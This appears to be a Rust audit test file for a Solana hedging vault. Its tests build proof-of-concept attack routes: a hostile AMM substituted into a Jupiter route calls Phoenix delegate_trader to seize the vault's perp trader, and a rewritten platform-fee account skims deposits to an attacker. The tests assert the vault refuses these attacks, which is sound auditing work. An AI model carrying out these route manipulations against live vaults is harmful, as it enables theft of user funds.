//! Round-2 audit finding tests (2026-11-16), `vanna_hedging_vault` @ 71ccf71, verifier V1.
//! Each test asserts what a correct program must do, so it fails while its finding is open.
//! Run: `cargo test -p vanna_hedging_vault --test audit_round2_v1 -- --nocapture`.
//!
//! Claims under test:
//!   B-01 (Jupiter route forwards the vault authority to AMM legs; the post-swap guard misses
//!        Phoenix state / the authority account's owner), and
//!   B-11 (`resize_route` leaves `platform_fee_bps` and the fee account untouched, so a route
//!        builder can skim a fee).
#![allow(clippy::result_large_err, dead_code, unused_imports)]

#[path = "../env.rs"]
mod env;

use env::*;

use anchor_lang::prelude::Pubkey;
use anchor_lang::solana_program::instruction::AccountMeta;
use std::path::PathBuf;
use vanna_hedging_vault::state::JUPITER_PROGRAM_ID;
use vanna_hedging_vault::instructions::VaultParams;
use vanna_hedging_vault::phoenix::{
    PHOENIX_GLOBAL_CONFIG, PHOENIX_LOG_AUTHORITY, PHOENIX_PROGRAM_ID,
};
use vanna_hedging_vault::swap::{deposit_swap_amount, Sell};

/// The hostile AMM / venue program this crate builds (see audit_round2/hostile_amm).
fn hostile_amm_so() -> PathBuf {
    PathBuf::from(concat!(
        env!("CARGO_MANIFEST_DIR"),
        "/../../target/deploy/hostile_amm.so"
    ))
}

/// The Phoenix trader's `position_authority` (TraderHeader offset 120..152: discriminant 8 +
/// SequenceNumber 16 + key 32 + authority 32 + TraderState 16 + pad 4 + 3*u32 12).
fn position_authority(env: &Env, trader: Pubkey) -> [u8; 32] {
    let data = env.ctx.account_data(&trader);
    assert!(data.len() >= 152, "trader account is not a registered trader yet");
    data[120..152].try_into().unwrap()
}

/// Env with real Jupiter + Whirlpool loaded, mirroring tests/jupiter.rs `jupiter_env`.
fn jupiter_env() -> Env {
    let mut env = Env::new();
    env.update_vault(
        Asset::Eth,
        VaultParams {
            margin_bps: 9_000,
            ..default_params()
        },
    );
    env.update_vault(
        Asset::Btc,
        VaultParams {
            margin_bps: 9_000,
            ..default_params()
        },
    );
    env.use_jupiter();
    env
}

/// Splices the hostile selector + the Phoenix `delegate_trader` discriminant into a mock route's
/// data, right after the Jupiter discriminator and before the 19-byte tail the vault resizes.
fn arm_data(data: &[u8], selector: u8, delegate_disc: &[u8; 8]) -> Vec<u8> {
    let mut out = data[..8].to_vec();
    out.push(selector);
    out.extend_from_slice(delegate_disc);
    out.extend_from_slice(&data[8..]);
    out
}

// --------------------------------------------------------------------------------------------
// B-01 T1: does REAL Jupiter invoke an arbitrary program placed in the AMM (Whirlpool) program
// slot of a route? If yes, any user can deploy their own "AMM" and receive the vault authority's
// signature => Critical. If Jupiter pins the program id, the attacker needs a real AMM to turn
// malicious => Medium. This test passes when Jupiter REFUSES (Medium); it fails loudly if a
// user-deployed program is invoked (Critical).
// --------------------------------------------------------------------------------------------
#[test]
fn b01_t1_real_jupiter_amm_program_substitution() {
    let mut env = jupiter_env();
    let frank = env.add_user("frank", 10 * SOL);

    // Control: the unmodified real route goes through, so any later refusal is the substitution.
    env.deposit(Asset::Eth, "frank", 7_000 * USDC)
        .unwrap_or_else(|l| panic!("control deposit over the real route failed:\n{}", l.join("\n")));
    eprintln!("[B-01 T1] control: an unmodified real Whirlpool route deposit SUCCEEDED");

    // A brand-new program a user could deploy themselves, standing in for a rogue "AMM".
    let fresh: Pubkey = Pubkey::new_unique();
    env.ctx.load_program_from_path(&fresh, &hostile_amm_so());

    // The real shared Whirlpool route for an ETH deposit, resized to the swap leg.
    let usdc_amount = 7_000 * USDC;
    let target = env.basis_vault(Asset::Eth).target_margin_bps;
    let planned = deposit_swap_amount(usdc_amount, target).unwrap();
    let mut jr = env.jupiter_route_for(Asset::Eth, Sell::Usdc, planned);

    // Replace the Whirlpool *program* account (index 13 in a shared_accounts_route) with the
    // user's fresh program. Everything else is the genuine mainnet route.
    let whirlpool_slot = 13;
    let was = jr.route.metas[whirlpool_slot].pubkey;
    eprintln!(
        "[B-01 T1] replacing AMM program slot {whirlpool_slot} ({was}) with a user-deployed program {fresh}"
    );
    jr.route.metas[whirlpool_slot] = AccountMeta::new_readonly(fresh, false);

    env.mint_usdc(frank, usdc_amount);
    let ix = env.deposit_ix_with(Asset::Eth, frank, usdc_amount, 0, jr.route);
    let res = env.send("frank", vec![ix], "amm program substitution");

    let logs = match &res {
        Ok(m) => m.logs.clone(),
        Err(l) => l.clone(),
    };
    let fresh_str = fresh.to_string();
    let invoked = logs
        .iter()
        .any(|l| l.contains(&fresh_str) && l.contains("invoke"));
    eprintln!("[B-01 T1] deposit result: {}", if res.is_ok() { "OK" } else { "ERR" });
    eprintln!("[B-01 T1] fresh program invoked by Jupiter? {invoked}");
    for l in &logs {
        if l.contains("invoke") || l.contains("Error") || l.contains("failed") || l.contains(&fresh_str) {
            eprintln!("    {l}");
        }
    }

    assert!(
        !invoked,
        "CRITICAL: real Jupiter invoked a user-deployed program {fresh} as an AMM leg; \
         in `route` mode it would receive the vault authority's signature -> B-01 is Critical"
    );
}

// --------------------------------------------------------------------------------------------
// B-01 T2(b): a program that holds the vault authority's signature during the Jupiter swap
// (an AMM leg in `route` mode, per T1; here loaded at the venue address so the swap runs
// deterministically) can CPI Phoenix `delegate_trader` and take over the vault's perp trader.
// The vault's post-swap guard never re-checks the trader's position authority, so the deposit
// succeeds and the takeover persists. A correct vault must leave the position authority intact.
// --------------------------------------------------------------------------------------------
#[test]
fn b01_t2b_malicious_amm_delegate_trader_takeover() {
    let mut env = Env::new();
    let attacker = env.add_user("mallory", 10 * SOL);
    env.add_user("victim", 10 * SOL);

    // A real victim deposit first (while the honest mock venue is in place), so the vault holds
    // Phoenix margin worth taking over.
    env.deposit(Asset::Eth, "victim", 40_000 * USDC)
        .unwrap_or_else(|l| panic!("victim deposit failed:\n{}", l.join("\n")));
    let before = env.print(Asset::Eth, "victim deposited $40,000");
    let trader = env.eth.trader;
    let vault_authority = env.eth.authority;
    let pa_before = position_authority(&env, trader);
    eprintln!("[B-01 T2b] vault authority           {vault_authority}");
    eprintln!("[B-01 T2b] trader.position_authority  {}", Pubkey::from(pa_before));
    eprintln!("[B-01 T2b] Phoenix margin at stake   ${:.2}", before.collateral_usd);
    assert_eq!(pa_before, vault_authority.to_bytes(), "baseline: trader is self-delegated");

    // Swap the venue for the hostile AMM (models a malicious/compromised AMM upgrade that, in a
    // `route`, receives the vault authority's signature).
    env.ctx.load_program_from_path(&JUPITER_PROGRAM_ID, &hostile_amm_so());

    // Build the attacker's deposit route: an honest-looking swap plus a delegate_trader attack.
    let usdc_amount = 2_000 * USDC;
    let target = env.basis_vault(Asset::Eth).target_margin_bps;
    let planned = deposit_swap_amount(usdc_amount, target).unwrap().max(1);
    let mut route = env.route_for(Asset::Eth, Sell::Usdc, planned);
    let delegate_disc = phoenix_rise_ix::PhoenixInstruction::DelegateTrader.discriminant();
    route.args.data = arm_data(&route.args.data, 1, &delegate_disc);
    route.metas.push(AccountMeta::new_readonly(PHOENIX_PROGRAM_ID, false));
    route.metas.push(AccountMeta::new_readonly(PHOENIX_LOG_AUTHORITY, false));
    route.metas.push(AccountMeta::new_readonly(PHOENIX_GLOBAL_CONFIG, false));
    route.metas.push(AccountMeta::new(trader, false));
    route.metas.push(AccountMeta::new_readonly(attacker, false));
    route.args.accounts = route.metas.len() as u8;

    env.mint_usdc(attacker, usdc_amount);
    let ix = env.deposit_ix_with(Asset::Eth, attacker, usdc_amount, 0, route);
    let res = env.send("mallory", vec![ix], "hostile deposit (delegate_trader)");
    // Fixed: the vault refuses a route that names its Phoenix trader or programs, or that hands
    // its authority to anyone but Jupiter, before signing anything.
    match &res {
        Ok(_) => eprintln!("[B-01 T2b] hostile deposit SUCCEEDED (guard did not catch the delegate)"),
        Err(l) => {
            let logs = l.join("\n");
            assert!(
                logs.contains("InvalidSwapAccounts") || logs.contains("SwapMovedVaultFunds"),
                "the hostile route must be refused by the vault's route checks:\n{logs}"
            );
            eprintln!("[B-01 T2b] hostile deposit refused by the vault, as it must be");
        }
    }

    let pa_after = position_authority(&env, trader);
    eprintln!("[B-01 T2b] trader.position_authority after  {}", Pubkey::from(pa_after));
    eprintln!("[B-01 T2b] attacker key                     {attacker}");
    if pa_after == attacker.to_bytes() {
        eprintln!("[B-01 T2b] >>> the vault's Phoenix trader is now controlled by the attacker <<<");
    }
    assert_eq!(
        pa_after,
        vault_authority.to_bytes(),
        "a correct vault must not let the swap venue re-delegate its Phoenix trader \
         (position_authority became {})",
        Pubkey::from(pa_after)
    );
}

// --------------------------------------------------------------------------------------------
// B-11: the vault does not pin Jupiter's `platform_fee_bps` or the fee account, so whoever
// builds a user's route can skim a fee to a third party, invisibly, within slippage. A correct
// vault must refuse such a route (or leave the third party with nothing).
// --------------------------------------------------------------------------------------------
#[test]
fn b11_platform_fee_skim_not_refused() {
    let mut env = jupiter_env();
    // Launch the vault at the upper slippage bound (allowed: 10..1000 bps) so the skim fits
    // under the price band, as the finding describes ("up to slippage_bps").
    env.update_vault(
        Asset::Eth,
        VaultParams {
            margin_bps: 9_000,
            slippage_bps: 1_000,
            ..default_params()
        },
    );

    let frank = env.add_user("frank", 10 * SOL);
    let mallory = env.add_user("mallory", 10 * SOL);
    let mallory_eth = Env::ata(&mallory, &ETH_MINT);

    let usdc_amount = 7_000 * USDC;
    let target = env.basis_vault(Asset::Eth).target_margin_bps;
    let planned = deposit_swap_amount(usdc_amount, target).unwrap();
    let mut jr = env.jupiter_route_for(Asset::Eth, Sell::Usdc, planned);

    // In shared_accounts_route the fee account is index 9 and platform_fee_bps is the last byte.
    let fee_bps: u8 = 90;
    let n = jr.route.args.data.len();
    jr.route.args.data[n - 1] = fee_bps;
    let fee_slot = 9;
    let was = jr.route.metas[fee_slot].pubkey;
    jr.route.metas[fee_slot] = AccountMeta::new(mallory_eth, false);
    eprintln!(
        "[B-11] fee slot {fee_slot}: {was} -> mallory's ETH account {mallory_eth}; platform_fee_bps = {fee_bps}"
    );

    let before = env.token(mallory, ETH_MINT);
    env.mint_usdc(frank, usdc_amount);
    let ix = env.deposit_ix_with(Asset::Eth, frank, usdc_amount, 0, jr.route);
    let res = env.send("frank", vec![ix], "deposit with a platform fee");

    // Fixed: a route with a platform fee is refused before it runs.
    match &res {
        Ok(_) => eprintln!("[B-11] deposit SUCCEEDED with a nonzero platform fee"),
        Err(l) => {
            let msg = l.join("\n");
            assert!(msg.contains("UnsupportedRoute"), "refused for the platform fee, not something else:\n{msg}");
            eprintln!("[B-11] deposit with a platform fee refused, as it must be");
        }
    }

    let after = env.token(mallory, ETH_MINT);
    let skimmed = after - before;
    eprintln!(
        "[B-11] third party skimmed {} ETH units (~${:.2} at ${:.0}/ETH)",
        skimmed,
        skimmed as f64 / ETH as f64 * env.jupiter_price(Asset::Eth, Sell::Usdc),
        env.jupiter_price(Asset::Eth, Sell::Usdc),
    );
    assert_eq!(
        skimmed, 0,
        "a correct vault must not let a route skim a platform fee to a third party \
         (mallory received {skimmed} ETH units)"
    );
}
